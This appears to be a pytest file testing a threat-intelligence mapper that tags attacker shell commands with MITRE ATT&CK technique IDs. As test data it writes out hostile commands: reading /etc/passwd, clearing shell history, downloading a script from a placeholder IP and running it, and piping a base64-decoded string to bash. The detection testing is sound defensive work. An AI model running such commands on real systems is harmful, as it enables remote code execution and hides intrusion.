"""ATT&CK mapping: a fixed set of attacker commands and the techniques they must tag."""
import pytest

from threat_intel import mitre_mapper


def techniques(cmd):
    return {t["technique_id"] for t in mitre_mapper.tag_all(cmd)}


def test_rules_load_without_errors():
    assert mitre_mapper.load_rules()
    assert mitre_mapper.load_errors() == []


@pytest.mark.parametrize("cmd, expected", [
    ("uname -a", "T1082"),                                    # System Information Discovery
    ("ls", "T1083"),                                          # File and Directory Discovery
    ("cat /etc/passwd", "T1087.001"),                         # Local Account
    ("history -c", "T1070.003"),                              # Clear Command History
    ("wget http://198.51.100.7/x.sh -O /tmp/x.sh", "T1105"),  # Ingress Tool Transfer
    ("chmod +x /tmp/x.sh", "T1222.002"),                      # Linux and Mac Permissions
    ("echo c3NoLWtleQ== | base64 -d | bash", "T1140"),        # Deobfuscate/Decode
    ("echo c3NoLWtleQ== | base64 -d | bash", "T1059.004"),    # Unix Shell
])
def test_command_tags_technique(cmd, expected):
    assert expected in techniques(cmd)


def test_every_tag_names_its_rule_and_tactic():
    for tag in mitre_mapper.tag_all("wget http://198.51.100.7/x.sh; chmod +x x.sh; ./x.sh"):
        assert tag["technique_id"].startswith("T") and tag["tactic"] and tag["rule_id"]


def test_a_chain_is_tagged_per_command():
    chain = techniques("wget http://198.51.100.7/x.sh -O /tmp/x.sh; chmod +x /tmp/x.sh")
    assert {"T1105", "T1222.002"} <= chain


def test_plain_text_is_not_an_attack():
    assert techniques("") == set()
